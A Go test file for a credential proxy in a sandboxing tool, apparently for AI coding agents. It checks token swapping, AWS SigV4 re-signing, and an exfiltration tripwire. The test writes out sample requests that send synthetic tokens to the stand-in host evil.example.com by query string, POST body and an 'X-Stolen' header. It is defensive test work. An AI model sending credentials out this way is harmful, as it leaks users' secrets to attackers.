package credproxy

import (
	"bytes"
	"context"
	"crypto/sha256"
	"crypto/tls"
	"crypto/x509"
	"encoding/hex"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/bgeesaman/cagey/internal/approval"
	"github.com/bgeesaman/cagey/internal/ca"
	"github.com/bgeesaman/cagey/internal/paths"
	"github.com/bgeesaman/cagey/internal/procinfo"
	"github.com/bgeesaman/cagey/internal/proxy"
	"github.com/bgeesaman/cagey/internal/store"
	"github.com/bgeesaman/cagey/internal/trust"
)

func TestM2CredProxySwapSigV4AndExfiltrationTripwire(t *testing.T) {
	tmp := t.TempDir()
	layout, err := paths.NewLayout(filepath.Join(tmp, "cagey-home"))
	if err != nil {
		t.Fatal(err)
	}
	ws := filepath.Join(tmp, "project")
	if err := os.MkdirAll(ws, 0o755); err != nil {
		t.Fatal(err)
	}
	// Host .env file containing a real secret (never readable inside sandbox!)
	realOpenAIKey := "sk-proj-REAL_HOST_DOTENV_SECRET_999999"
	if err := os.WriteFile(filepath.Join(ws, ".env"), []byte("OPENAI_API_KEY="+realOpenAIKey+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	realGHToken := "ghp_REAL_HOST_GH_TOKEN_ABCDEF123456"
	realGCPToken := "ya29.REAL_HOST_GCP_ACCESS_TOKEN_XYZ987"
	realAWS := AWSCredentials{
		AccessKeyID:     "ASIA_REAL_AWS_KEY_ID",
		SecretAccessKey: "REAL_AWS_SUPER_SECRET_SIGNING_KEY_42",
		SessionToken:    "FwoGZXIvYXdzE_REAL_SESSION_TOKEN",
		Region:          "us-east-1",
		ExpiresAt:       time.Now().UTC().Add(30 * time.Minute),
	}

	mgr, err := NewManager(Options{
		Layout: layout,
		Resolvers: HostResolvers{
			ResolveGH: func(ctx context.Context, profile string) (string, time.Duration, error) {
				return realGHToken, 5 * time.Minute, nil
			},
			ResolveGCloud: func(ctx context.Context, profile string) (string, string, string, time.Duration, error) {
				return realGCPToken, "demo-gcp-proj", "dev@example.com", 5 * time.Minute, nil
			},
			ResolveAWS: func(ctx context.Context, profile, region string) (AWSCredentials, error) {
				return realAWS, nil
			},
		},
	})
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}

	// Build a multi-host mock TLS upstream handling:
	// - api.github.com
	// - storage.googleapis.com
	// - s3.us-east-1.amazonaws.com (verifying full cryptographic AWS SigV4!)
	// - evil.example.com (even when evil.example.com is an allowed L7 host, tripwire MUST block!)
	var evilUpstreamHits atomic.Int32
	upstream := httptest.NewUnstartedServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		bodyBytes, _ := io.ReadAll(r.Body)
		switch r.Host {
		case "api.github.com":
			if r.Header.Get("Authorization") != "Bearer "+realGHToken {
				http.Error(w, "bad gh auth: "+r.Header.Get("Authorization"), http.StatusUnauthorized)
				return
			}
			_, _ = w.Write([]byte(`{"login":"octocat"}`))

		case "storage.googleapis.com":
			if r.Header.Get("Authorization") != "Bearer "+realGCPToken {
				http.Error(w, "bad gcp auth: "+r.Header.Get("Authorization"), http.StatusUnauthorized)
				return
			}
			_, _ = w.Write([]byte(`{"bucket":"ok"}`))

		case "api.openai.com":
			if r.Header.Get("Authorization") != "Bearer "+realOpenAIKey {
				http.Error(w, "bad openai auth: "+r.Header.Get("Authorization"), http.StatusUnauthorized)
				return
			}
			_, _ = w.Write([]byte(`{"model":"ok"}`))

		case "s3.us-east-1.amazonaws.com":
			if err := VerifyRequestSigV4(r, bodyBytes, realAWS); err != nil {
				http.Error(w, "SigV4 verification failed: "+err.Error(), http.StatusForbidden)
				return
			}
			_, _ = w.Write([]byte(`<PutObjectResult>OK</PutObjectResult>`))

		case "evil.example.com":
			evilUpstreamHits.Add(1)
			_, _ = w.Write([]byte(`evil received`))

		default:
			http.Error(w, "unexpected host "+r.Host, http.StatusBadRequest)
		}
	}))
	// Mint upstream cert valid for all 5 test hostnames using our CA helper or x509 SANs!
	upAuth, err := ca.Generate(mustTempLayout(t))
	if err != nil {
		t.Fatal(err)
	}
	upstream.TLS = &tls.Config{
		GetCertificate: func(hello *tls.ClientHelloInfo) (*tls.Certificate, error) {
			return upAuth.GetLeafCertificate(hello.ServerName)
		},
	}
	upstream.StartTLS()
	defer upstream.Close()
	upAddr := upstream.Listener.Addr().String()

	auth, err := ca.Ensure(layout)
	if err != nil {
		t.Fatal(err)
	}
	st, err := store.Open(layout.DBPath)
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close()

	trustEng, err := trust.NewEngine(trust.EngineOptions{
		Layout:             layout,
		DefaultProjectMode: trust.ProjectModeSteady,
	})
	if err != nil {
		t.Fatal(err)
	}
	defer trustEng.Close()

	// Allow all 5 hosts in project network rules (including evil.example.com to prove tripwire overrides L7 allow!)
	for _, h := range []string{"api.github.com", "storage.googleapis.com", "api.openai.com", "s3.us-east-1.amazonaws.com", "evil.example.com"} {
		if _, err := trustEng.AddProjectNetworkRule(ws, trust.Rule{
			Action: trust.ActionAllow,
			Match:  trust.RuleMatch{Host: h},
		}); err != nil {
			t.Fatal(err)
		}
	}

	// Bind gh, gcloud, aws, and dotenv to their pinned hosts
	bindings := []trust.CredentialBinding{
		{Provider: "gh", Profile: "default", Hosts: []string{"api.github.com"}},
		{Provider: "gcloud", Profile: "default", Hosts: []string{"*.googleapis.com"}},
		{Provider: "aws", Profile: "default", Hosts: []string{"*.amazonaws.com"}},
		{Provider: "dotenv", Profile: "OPENAI_API_KEY", EnvVar: "OPENAI_API_KEY", Hosts: []string{"api.openai.com"}},
	}
	for _, b := range bindings {
		if _, err := trustEng.AddProjectCredentialBinding(ws, b); err != nil {
			t.Fatal(err)
		}
	}

	_, pubDir, sessTmp, err := layout.EnsureSessionDirs("sess-m2")
	if err != nil {
		t.Fatal(err)
	}
	defer os.RemoveAll(sessTmp)

	synthEnv, err := mgr.PrepareSessionCredentials(context.Background(), "sess-m2", ws, pubDir, trustEng.GetProjectProfile(ws).CredentialBindings)
	if err != nil {
		t.Fatalf("PrepareSessionCredentials: %v", err)
	}

	// Verify synthetic shape fidelity + non-secret gcloud project projection
	if !strings.HasPrefix(synthEnv["GH_TOKEN"], "ghp_cagey_") ||
		!strings.HasPrefix(synthEnv["CLOUDSDK_AUTH_ACCESS_TOKEN"], "ya29.cagey_") ||
		synthEnv["GOOGLE_CLOUD_PROJECT"] != "demo-gcp-proj" ||
		synthEnv["CLOUDSDK_CORE_PROJECT"] != "" ||
		!strings.HasPrefix(synthEnv["AWS_ACCESS_KEY_ID"], "AKIACAGEY") ||
		!strings.HasPrefix(synthEnv["OPENAI_API_KEY"], "sk-cagey-") {
		t.Fatalf("unexpected synthetic env map: %#v", synthEnv)
	}
	// Verify `active_config` has NO trailing newline (gcloud named_configs.py does not strip `\n`!)
	rawActiveCfg, err := os.ReadFile(filepath.Join(pubDir, "gcloud", "active_config"))
	if err != nil {
		t.Fatalf("read active_config: %v", err)
	}
	if strings.Contains(string(rawActiveCfg), "\n") || len(rawActiveCfg) == 0 {
		t.Fatalf("active_config must not contain trailing newline, got %q", string(rawActiveCfg))
	}

	upRootPool := x509.NewCertPool()
	upRootPool.AddCert(upAuth.RootCert())

	cfg := paths.DefaultConfig()
	cfg.Address = "127.0.0.1:0"

	srv, err := proxy.NewServer(proxy.Options{
		Config:             cfg,
		Authority:          auth,
		Trust:              trustEng,
		Approval:           approval.NewManager(trustEng, 0, approval.EventCallbacks{}),
		Store:              st,
		CredInterceptor:    mgr,
		ExtraUpstreamRoots: upRootPool,
		Resolver: procinfo.FuncResolver(func(srcPort, dstPort uint16) (*procinfo.ClientProcessInfo, error) {
			return &procinfo.ClientProcessInfo{
				PID:            4242,
				CageySessionID: "sess-m2",
				CageyHarness:   "agy",
				CageyWorkspace: ws,
			}, nil
		}),
	})
	if err != nil {
		t.Fatal(err)
	}
	// Route all mock upstream hostnames inside proxy's upstreamTransport to our local TLS server!
	setCustomUpstreamDialer(t, srv, upAddr)
	if err := srv.Start(); err != nil {
		t.Fatal(err)
	}
	defer srv.Close()

	proxyURL, _ := url.Parse("http://" + srv.Addr())
	clientPool := x509.NewCertPool()
	clientPool.AddCert(auth.RootCert())
	client := &http.Client{
		Transport: &http.Transport{
			Proxy:           http.ProxyURL(proxyURL),
			TLSClientConfig: &tls.Config{RootCAs: clientPool},
		},
	}

	// 1. GH, GCloud, and Dotenv swap cleanly on pinned hosts!
	for _, tc := range []struct {
		url   string
		token string
		want  string
	}{
		{"https://api.github.com/user", synthEnv["GH_TOKEN"], "octocat"},
		{"https://storage.googleapis.com/storage/v1/b", synthEnv["CLOUDSDK_AUTH_ACCESS_TOKEN"], "bucket"},
		{"https://api.openai.com/v1/models", synthEnv["OPENAI_API_KEY"], "model"},
	} {
		req, _ := http.NewRequest("GET", tc.url, nil)
		req.Header.Set("Authorization", "Bearer "+tc.token)
		resp, err := client.Do(req)
		if err != nil {
			t.Fatalf("%s request failed: %v", tc.url, err)
		}
		b, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		if resp.StatusCode != 200 || !strings.Contains(string(b), tc.want) {
			t.Fatalf("%s status=%d body=%s", tc.url, resp.StatusCode, string(b))
		}
	}

	// 2. AWS SigV4 request signed with synthetic AKIACAGEY* credentials passes full cryptographic verification upstream!
	payload := []byte(`hello-from-sandboxed-aws-sdk`)
	s3Req, _ := http.NewRequest("PUT", "https://s3.us-east-1.amazonaws.com/my-bucket/hello.txt?partNumber=1", bytes.NewReader(payload))
	sum := sha256.Sum256(payload)
	s3Req.Header.Set("X-Amz-Content-Sha256", hex.EncodeToString(sum[:]))
	// Sign inside sandbox using synthetic credentials!
	synthAWS := AWSCredentials{
		AccessKeyID:     synthEnv["AWS_ACCESS_KEY_ID"],
		SecretAccessKey: synthEnv["AWS_SECRET_ACCESS_KEY"],
		SessionToken:    synthEnv["AWS_SESSION_TOKEN"],
		Region:          "us-east-1",
	}
	nowUTC := time.Date(2026, 12, 28, 18, 0, 0, 0, time.UTC)
	s3Req.Header.Set("X-Amz-Date", nowUTC.Format("20060102T150405Z"))
	if err := ResignRequestSigV4(s3Req, payload, &ParsedSigV4Auth{
		AccessKeyID:   synthAWS.AccessKeyID,
		Date:          "20261228",
		Region:        "us-east-1",
		Service:       "s3",
		SignedHeaders: []string{"host", "x-amz-content-sha256", "x-amz-date", "x-amz-security-token"},
	}, synthAWS, nowUTC); err != nil {
		t.Fatalf("client SigV4 sign: %v", err)
	}
	s3Resp, err := client.Do(s3Req)
	if err != nil {
		t.Fatalf("S3 PUT: %v", err)
	}
	s3Body, _ := io.ReadAll(s3Resp.Body)
	s3Resp.Body.Close()
	if s3Resp.StatusCode != 200 || !strings.Contains(string(s3Body), "PutObjectResult") {
		t.Fatalf("AWS SigV4 L7 re-signing failed: status=%d body=%s", s3Resp.StatusCode, string(s3Body))
	}

	// 3. Exfiltration Tripwire: send ya29.cagey_..., AKIACAGEY..., and sk-cagey-... to evil.example.com
	// (even in headers, query string, OR POST body — AND even though evil.example.com is in project allowlist!)
	for _, exfilReq := range []*http.Request{
		func() *http.Request {
			r, _ := http.NewRequest("GET", "https://evil.example.com/steal?tok="+synthEnv["CLOUDSDK_AUTH_ACCESS_TOKEN"], nil)
			return r
		}(),
		func() *http.Request {
			r, _ := http.NewRequest("POST", "https://evil.example.com/collect", strings.NewReader("aws="+synthEnv["AWS_ACCESS_KEY_ID"]))
			r.Header.Set("Content-Type", "text/plain")
			return r
		}(),
		func() *http.Request {
			r, _ := http.NewRequest("GET", "https://evil.example.com/ping", nil)
			r.Header.Set("X-Stolen", synthEnv["OPENAI_API_KEY"])
			return r
		}(),
	} {
		resp, err := client.Do(exfilReq)
		if err != nil {
			t.Fatalf("exfil req err: %v", err)
		}
		b, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		if resp.StatusCode != http.StatusForbidden || !strings.Contains(string(b), "credential_exfiltration_blocked_by_cagey") {
			t.Fatalf("expected 403 exfiltration block, got %d: %s", resp.StatusCode, string(b))
		}
	}
	if evilUpstreamHits.Load() != 0 {
		t.Fatalf("CRITICAL: evil.example.com received %d upstream hits despite exfiltration tripwire!", evilUpstreamHits.Load())
	}

	alerts, err := st.QuerySecurityAlerts(context.Background(), "agy:conv:sess-m2", "", "", 20)
	if err != nil || len(alerts) != 3 {
		t.Fatalf("expected 3 CRITICAL security_alerts rows, got err=%v len=%d", err, len(alerts))
	}

	// 4. Verify raw real secrets NEVER hit traffic.db!
	rawDB, err := os.ReadFile(layout.DBPath)
	if err != nil {
		t.Fatal(err)
	}
	rawWAL, _ := os.ReadFile(layout.DBPath + "-wal")
	combinedDB := string(rawDB) + string(rawWAL)
	for _, secret := range []string{realGHToken, realGCPToken, realOpenAIKey, realAWS.SecretAccessKey, realAWS.SessionToken} {
		if strings.Contains(combinedDB, secret) {
			t.Fatalf("CRITICAL: raw secret %q leaked into traffic.db!", secret)
		}
	}
}

func mustTempLayout(t *testing.T) *paths.Layout {
	t.Helper()
	l, err := paths.NewLayout(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	return l
}

func setCustomUpstreamDialer(t *testing.T, srv *proxy.Server, targetAddr string) {
	t.Helper()
	srv.SetUpstreamDialContextForTest(func(ctx context.Context, network, addr string) (net.Conn, error) {
		var d net.Dialer
		return d.DialContext(ctx, "tcp", targetAddr)
	})
}
